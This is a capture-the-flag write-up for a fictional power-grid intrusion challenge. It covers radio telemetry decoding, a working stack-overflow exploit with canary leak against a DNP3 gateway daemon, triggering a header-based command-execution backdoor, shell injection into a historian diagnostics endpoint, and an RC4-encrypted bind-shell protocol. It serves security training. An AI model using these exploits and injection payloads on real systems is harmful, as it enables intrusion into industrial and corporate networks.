# Shockwave

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | forensics, with misc, pwn, crypto and web questions |
| Challenges | 13, from Background Noise (100 points, 138 solves) to Smooth Criminal (200 points, 61 solves) |
| Flags | `HLB2026{...}` |

An attack on TervaGrid, the power grid operator of Tervalis. The mission has two halves on two instances:

- the **plant side**: a substation gateway that sends meter readings by radio, and talks DNP3 to the control centre;
- the **office side**: the TervaBill billing portal, its internal Git server (Gitea, which also hosts a private npm registry), and the way from the office network to the plant floor.

| Question | Challenge | Section |
|---|---|---|
| 1. what's hidden in the radio telemetry? | Background Noise | [The radio band](#1-the-radio-band) |
| 2. take over the gateway | Live Wire | [The gateway](#2-root-on-the-gateway) |
| 3. the implant that keeps the hijack going | Sleeper | [Persistence](#3-the-sleeper) |
| 4. the master password in the config | StrongBox | [The vault](#4-the-strongbox) |
| 5. what was tampered with in Git? | Pathogen | [Supply chain](#5-a-poisoned-dependency) |
| 6. when did it reach production? | NightShift | [Deployment](#6-the-night-shift) |
| 7. whose credentials leaked? | Original Sin | [The leak](#7-the-original-sin) |
| 8. what triggers the backdoor? | Knock Knock | [The backdoor](#8-knock-knock) |
| 9. the IT/OT crossing | The Ferryman | [The crossing](#9-the-ferryman) |
| 10. what runs at night? | Moonwalking | [The night job](#10-moonwalking) |
| 11. the second way back in | Deadman | [SSH key](#11-deadman) |
| 12. the secret in old backups | Cold Storage | [Backups](#12-cold-storage) |
| 13. decrypt the operator's session | Smooth Criminal | [The session](#13-smooth-criminal) |

Instance addresses changed at every launch, so they're written as host names below. The addresses in the pcap of question 13 are documentation ranges.

## 1. The radio band

> une passerelle émet en continu, et un truc voyage clandestinement au milieu des trames de mesure.

We get a 10-minute WAV file (48 kHz, mono). It has 72 loud bursts of 5.4 seconds, every 8.4 seconds or so. Between them there's only white dither, values `-1`, `0` and `1`. Despite the title, the gaps are pure quantization noise: flat spectrum, no pattern. The data is in the bursts.

The instantaneous frequency of a burst jumps between two tones, 1200 Hz and 2200 Hz. That's **Bell 202 AFSK** at 1200 baud, the modem used by APRS and old telemetry links. `multimon-ng -a AFSK1200` decoded nothing, because it expects AX.25 packets, and this signal carries plain serial bytes (UART 8N1).

So we demodulated it ourselves. Two correlators measure how much of each tone is present:

```python
import numpy as np
from scipy.signal import firwin, lfilter

fs = 48000
t = np.arange(len(x)) / fs
lp = firwin(101, 600 / (fs / 2))

def mag(f):
    c = x * np.exp(-2j * np.pi * f * t)
    return np.abs(lfilter(lp, 1, c.real) + 1j * lfilter(lp, 1, c.imag))

soft = mag(2200.0) - mag(1200.0)   # < 0 means the 1200 Hz tone: a 1
```

- Multiplying by `exp(-2jπft)` shifts tone `f` down to 0 Hz, and the low-pass filter keeps only what's near it.
- At 1200 baud and 48 kHz, one bit lasts 40 samples. We sample `soft` once per bit.

Then UART decoding: the line rests at 1, a 0 is a start bit, then 8 data bits, least significant first, then a stop bit:

```python
def uart(bits):
    out = bytearray(); i = 0; n = len(bits)
    while i < n:
        if bits[i] == 1:
            i += 1; continue
        if i + 9 <= n:
            v = 0
            for j in range(8):
                v |= (bits[i + 1 + j] << j)
            out.append(v); i += 10
        else:
            break
    return bytes(out)
```

Two kinds of lines come out:

```text
TLM|PST-NORD-01|FEEDER-03|MTR-1001|kwh=0.760|V=230.4|I=4.4|brk=1
EXF|0000|H4sIAAAAAAAAA+3Sy0rDQBQG4Kz7FAfcp3NN6MKFJaEGL4U0
```

`TLM` lines are meter readings. `EXF` lines are the smuggled data: a sequence number and a base64 slice. `H4sI` is how gzip's magic bytes `1f 8b 08` look in base64. Some bursts cut lines short, so for each sequence number we kept the longest copy:

```python
import base64, gzip
chunks = {}
for l in exf_lines:
    _, seq, payload = l.split(b'|')[:3]
    seq = int(seq)
    if seq not in chunks or len(payload) > len(chunks[seq]):
        chunks[seq] = payload
b64 = b''.join(chunks[s] for s in sorted(chunks))
tar = gzip.decompress(base64.b64decode(b64 + b'=' * (-len(b64) % 4)))
```

Eight chunks give a tar archive with one file, `master_control.key`:

```text
# TervaGrid grid master control credential — DO NOT DISTRIBUTE
GRID_MASTER_KEY=HLB2026{...}
```

## 2. Root on the gateway

The gateway is a DNP3 outstation on TCP port 20000, and we get its daemon, `dnp3d`: a stripped 64-bit ELF, **not PIE** (fixed code addresses), with a **stack canary**. Reversing it showed two request types that matter:

- a request starting with `05 65` sends back `0x50` bytes from a stack buffer at `rbp-0x50`. The canary sits at `rbp-0x8`, so bytes 72 to 80 of the answer are the canary;
- a request starting with `05 64` reads a length from byte 2 and passes it straight to `memcpy` into that same buffer. A length of 96 reaches the return address.

The binary also contains an "engineering console" function at `0x401296`. It calls `setuid(0)`, `setgid(0)` and starts `/bin/sh`, with the client socket already connected to its input and output.

A canary stops an overflow only if the attacker doesn't know it. Here the first request leaks it, so the exploit is two connections:

```python
import socket, struct, time

HOST, PORT = "<gateway>", 20000

def leak_canary():
    sock = socket.create_connection((HOST, PORT))
    sock.sendall(b"\x05\x65\x00\x00\x00")
    time.sleep(0.3)
    data = sock.recv(200)
    sock.close()
    return data[72:80]

def exploit(canary, command):
    body = b"A" * 72 + canary + b"B" * 8 + struct.pack("<Q", 0x401296)
    sock = socket.create_connection((HOST, PORT))
    sock.settimeout(5)
    sock.sendall(bytes([0x05, 0x64, 0x60, 0x00]) + body)
    time.sleep(0.5)
    sock.recv(4096)
    sock.sendall(command.encode() + b"\n")
    out = bytearray()
    try:
        while chunk := sock.recv(4096):
            out += chunk
    except TimeoutError:
        pass
    return out.decode(errors="replace")

print(exploit(leak_canary(), "id"))
# uid=0(root) gid=0(root) groups=0(root)
```

- 72 bytes of padding, then the canary put back where it was, 8 bytes for the saved `rbp`, and the console's address as the return address.
- `0x60` is the length, 96.

The canary leaked on the first connection is still the right one on the second, which is what makes the attack work. The flag of Live Wire is on the gateway.

## 3. The Sleeper

As root, the process list shows a hidden script, started by `/opt/gw/entrypoint.sh`:

```text
root  /bin/sh /opt/gw/.tervasync
```

It archives `/opt/gw/staging`, encodes it in base64, cuts it into chunks and writes them as `EXF|0000|H4sIA...` lines into `/opt/gw/.radio/inject.txt`. The normal radio loop adds those lines to its telemetry frames: that's exactly what we decoded in question 1. The script also touches `/opt/gw/.radio/.beacon` every 60 seconds.

It also defines a variable it never uses:

```text
SYNC_TAG=OxQFfV1Bbjw8AUBrN3wfLDB2JVkQM3IQGRtrGDteH2sqfBkBITo=
```

Base64-decoded, then XORed with the repeating key `sXGOmsXGOm`, it gives the Sleeper flag:

```python
import base64
c = base64.b64decode("OxQFfV1Bbjw8AUBrN3wfLDB2JVkQM3IQGRtrGDteH2sqfBkBITo=")
key = b"sXGOmsXGOm"
print(bytes(v ^ key[i % len(key)] for i, v in enumerate(c)).decode())
```

## 4. The StrongBox

The master password is in `/opt/gw/data/gateway.conf`:

```ini
[auth]
serial = TVG-SGW-4417-EE
op_password = TVGV:/iz9FinsubPg6vfi9wZyCRZEQDlt6u6wZcIvXV+7+Z4TzDsXLife
```

The vendor tool `/opt/gw/tvguard` produces that format: it XORs the password with a stream, base64-encodes it and adds `TVGV:`. The stream depends only on the serial number, which is written right next to it. It starts from the sum of the serial's bytes, and for each byte updates `state = state * 33 + 47` on 16 bits. XOR is its own inverse, so the same steps decrypt:

```python
import base64
serial = b"TVG-SGW-4417-EE"
ct = base64.b64decode("/iz9FinsubPg6vfi9wZyCRZEQDlt6u6wZcIvXV+7+Z4TzDsXLife")
state = sum(serial) & 0xffff
pt = bytearray()
for i, v in enumerate(ct):
    state = (state * 33 + 47) & 0xffff
    pt.append((v ^ serial[i % len(serial)] ^ (state >> 5)) & 0xff)
print(pt.decode())
```

The output is the password, and the flag.

## 5. A poisoned dependency

Now the office side. The billing repository `tervagrid/billing` is short, so we read its whole history:

```bash
git log -p --stat
```

Its `.npmrc` sends the `@tervagrid` packages to the internal registry. Commit `eedf9f7`, titled `chore: update @tervagrid/tervalog (log format)`, bumps the logging middleware from `1.4.6` to `1.4.7`. We downloaded both versions from the registry (no authentication needed) and compared them:

```bash
G=http://<gitea>:3000
for v in 1.4.6 1.4.7; do
  curl -s "$G/api/packages/tervagrid/npm/%40tervagrid%2Ftervalog/-/$v/tervalog-$v.tgz" -o $v.tgz
  mkdir -p $v && tar xzf $v.tgz -C $v
done
diff -ru 1.4.6/package/index.js 1.4.7/package/index.js
```

`1.4.6` is a 9-line logger that only uses `fs`. `1.4.7` is one long obfuscated line that also loads `child_process`. A logger has no reason to start processes. The answer, `@tervagrid/tervalog@1.4.7`, went to a validation service on port 1337, which returned the flag.

## 6. The night shift

The repo is deployed from Git, so its commits are the deployment history:

| Commit | UTC | Subject |
|---|---|---|
| `56821bb` | 2025-11-05 09:12:00 | init scaffold |
| `7066cce` | 2025-11-06 18:40:00 | .gitignore, drop env |
| `d5084ef` | 2026-02-18 14:03:00 | invoice endpoint |
| `3713f38` | 2026-05-09 11:27:00 | logging via tervalog |
| `eedf9f7` | 2026-06-11 02:14:00 | update tervalog (1.4.7) |

Every normal change happened during working hours. The malicious bump landed at 02:14 at night. The flag is that moment, `2026-06-11T02:14:00Z`.

## 7. The Original Sin

The first commit, `56821bb`, included a `.env` file with a Gitea access token. The next day, `7066cce` deleted the file and added a `.gitignore`, but the token stays readable in history:

```bash
git show 56821bb:.env
# GITEA_PAT=e713…
```

Whose token is it? Its scope doesn't allow `/api/v1/user`, so the API won't say:

```text
token does not have at least one of required scope(s): [read:user]
```

Gitea has three users: `tvsadmin`, `horace.ade` and `dora.ganon`. One of our write-ups first leaned towards `dora.ganon`: the only account with no history at all, and a name that fits "original sin". The repository says otherwise. The token can push to `billing`, the only collaborator with push rights there is `horace.ade`, and `horace.ade` wrote every commit, including the one that leaked the `.env`. The flag is `horace.ade`.

## 8. Knock Knock

To see what triggers the backdoor without running it for real, we loaded the package with a fake `child_process` that only logs what it receives:

```javascript
const Module = require('module');
const orig = Module._load;
Module._load = function (req) {
  if (req === 'child_process')
    return new Proxy(orig.apply(this, arguments), {
      get: (t, p) => (...a) => { console.log('SINK', String(p), a[0], a[1]);
        const cb = a.find(x => typeof x === 'function'); if (cb) cb(null, 'STUB', ''); },
    });
  return orig.apply(this, arguments);
};
const mw = require('@tervagrid/tervalog')({ file: '/dev/null' });
const headers = new Proxy({}, { get: (t, p) => (console.log('HEADER', String(p)), t[p]) });
mw({ method: 'GET', url: '/', headers }, { end: v => console.log('RES', v) }, () => {});
```

The `headers` proxy prints every header the code reads. The middleware reads `x-tervalog-trace`, base64-decodes it, runs it with `child_process.exec` (8-second timeout) and puts the output in the HTTP response. In `server.js` it's the first middleware, so any URL works:

```bash
run(){ P=$(printf '%s' "$1" | base64 -w0); curl -s -H "x-tervalog-trace: $P" http://<billing-01>:3001/; }
run 'id'
# uid=0(root) gid=0(root) groups=0(root)
```

The Knock Knock flag was in the `FLAG` environment variable and in `/root/flag.txt`. A second one, `HLB2026{local_test}` in `/entrypoint.sh`, is a placeholder.

## 9. The Ferryman

> The office network and the plant floor are never meant to touch.

`billing-01` turns billing data into invoices, and gets the meter data from an OT historian. So it has two network interfaces: one on the office network, one on the plant floor (`/etc/hosts` lists both). `server.js` names its neighbour:

```js
const HISTORIAN = process.env.HISTORIAN_URL || 'http://historian:8080';
```

Through the backdoor, the historian's API answered from the OT side:

```bash
run "curl -s http://historian:8080/api"
```

```json
{"service":"historian","role":"OT telemetry gateway","endpoints":[
  "GET /api/health","GET /api/meters","GET /api/consumption?meter=&from=&to=",
  "GET /api/readings?meter=&limit=","POST /api/ingest",
  "GET /api/gateway/diag?host=   # OT gateway reachability check"]}
```

A diagnostic endpoint that runs `ping <host>` is a classic injection spot. It passes `host` to a shell:

```bash
run "curl -s -G 'http://historian:8080/api/gateway/diag' --data-urlencode 'host=127.0.0.1; id'"
# PING 127.0.0.1 ...
# uid=0(root) gid=0(root) groups=0(root)
```

`--data-urlencode` encodes the `;` and the spaces so they reach the API intact. The flag is in `/root/flag.txt` on the historian.

## 10. Moonwalking

> Quelque chose qu'ils ont laissé sur le serveur de facturation exécute leurs ordres discrètement, une fois la nuit tombée.

"Once night falls" pointed to scheduled tasks:

```text
/etc/cron.d/tervabill-backup:  0 2 * * * root /opt/tervabill/nightly-backup.sh
```

The script really does a database backup with `scp` to `backup-01`. Its last line is the actual payload:

```sh
pgrep -f .sync-agent.js >/dev/null 2>&1 || node /opt/tervabill/.sync-agent.js &
```

`.sync-agent.js` is an obfuscated Node.js bind shell on TCP port 80. A client first sends `SYNC/1 4417` in clear text. After that, every message is a command encrypted with RC4 under the key `T3rv4Gr1d_C2_2026`, and the output comes back encrypted the same way. The agent listens on `::`, so the port shows in `/proc/net/tcp6` but not in `/proc/net/tcp`. We wrote a small RC4 client and got `uid=0(root)` back through the agent itself.

Finding the flag took longer. These answers were all rejected:

- the launch command, `node /opt/tervabill/.sync-agent.js`;
- the MD5 of `.sync-agent.js`;
- the RC4 key;
- `2026-06-18T02:14:00Z`, the timestamp shared to the second by the cron file, the script, the agent and `/root/.ssh/authorized_keys`;
- the attacker's public SSH key.

The answer was a string we had set aside as noise. `nightly-backup.sh` defines a `BUILD_TAG`, and the same string sits in a comment at the top of `.sync-agent.js`:

```text
KwoBCnZRcDhbdDx3LkgqVyg3ZypSNTcLKFIoJGd2DRkzCDQXGXsIOw==
```

Our notes say it decodes to the flag, but don't keep how. Here is a way to reproduce it. Every flag starts with `HLB2026{`, so XORing the first 8 decoded bytes with that prefix gives the key, if it's a repeating XOR:

```python
import base64
c = base64.b64decode('KwoBCnZRcDhbdDx3LkgqVyg3ZypSNTcLKFIoJGd2DRkzCDQXGXsIOw==')
print(bytes(a ^ b for a, b in zip(c, b'HLB2026{')))
# b'cFC8FcFC'
```

The key repeats after 5 bytes: `cFC8F`. XORing the whole string with it gives the flag, whose text describes the agent listening on port 80.

## 11. Deadman

> Un second chemin de retour est câblé en dur dans le serveur de facturation.

`/root/.ssh/authorized_keys` holds an Ed25519 key with the comment `root@billing-01`. The server also has a legitimate key for backups, `/opt/tervabill/.ssh/backup_key` (comment `tervabill-backup@billing-01`). Comparing fingerprints showed they're unrelated keys, and the root one has the same 2026-06-18 02:14:00 timestamp as the rest of the implant. The flag format asks for its SHA-256 fingerprint:

```bash
ssh-keygen -lf /root/.ssh/authorized_keys -E sha256
# 256 SHA256:CXx3e+n5… root@billing-01 (ED25519)
```

## 12. Cold Storage

The backup key opens `root@backup-01`. Old archives are kept there:

```text
/opt/tervagrid/backups/archive/billing-config-2026-05.tar.gz
```

It contains `etc-billing/.env.bak` with an `ADMIN_API_TOKEN`. The challenge asks for the secret "for which a key still works": this token was never rotated out of the backups, and its value is the flag.

## 13. Smooth Criminal

> Servez-vous de la capture ci-jointe et de la clé récupérée dans « Moonwalking ».

A 48 MB pcap, 104,625 packets, mostly normal traffic to the billing portal and fake SCADA traffic. The agent's knock is the needle: `SYNC/1` appears exactly once, in TCP stream 6040, from `203.0.113.66:54321` to `192.0.2.11:80`, on 19 June 2026 between 04:08:06 and 04:08:12.

```bash
tshark -r capture.pcap -q -z follow,tcp,raw,6040
```

The first two messages are in clear (`SYNC/1 4417` and `SYNC/1 OK 4417`). Every following message is RC4 with the key from question 10, and the cipher **restarts for each message**: decrypting the stream as one continuous RC4 flow gives garbage, decrypting each message separately gives text.

```python
def rc4(key, data):
    S = list(range(256)); j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256; S[i], S[j] = S[j], S[i]
    i = j = 0; out = bytearray()
    for b in data:
        i = (i + 1) % 256; j = (j + S[i]) % 256; S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

KEY = b"T3rv4Gr1d_C2_2026"
# each message after the knock: rc4(KEY, bytes.fromhex(msg))
```

The session, command by command:

```text
> id                     < uid=0(root) gid=0(root) groups=0(root)
> whoami                 < root
> hostname               < billing-01.tervagrid.trv
> pwd                    < /opt/tervabill
> ls -la /               < the root listing
> ls -la /opt/tervabill  < .ssh, .sync-agent.js, access.seed.log, dumps, nightly-backup.sh
> echo HTNPOxxYLDc4…     < the same string, echoed back
> uname -a               < Linux billing-01.tervagrid.trv 6.1.0-21-amd64 ...
```

Eight commands, all reconnaissance, plus one `echo` of a 64-character base64 string. That string took us a long time. Its 48 decoded bytes are all below `0x80`, which is very unlikely by chance and looks like text XORed with text. We tried repeating XOR at every period from 1 to 24, all the keys of the mission, decompression and a dozen encodings, and nothing came out readable. The question asks to reconstruct the session command by command, and our notes record the challenge as solved without keeping the exact answer we submitted, so we can't say more here about the `echo` string.
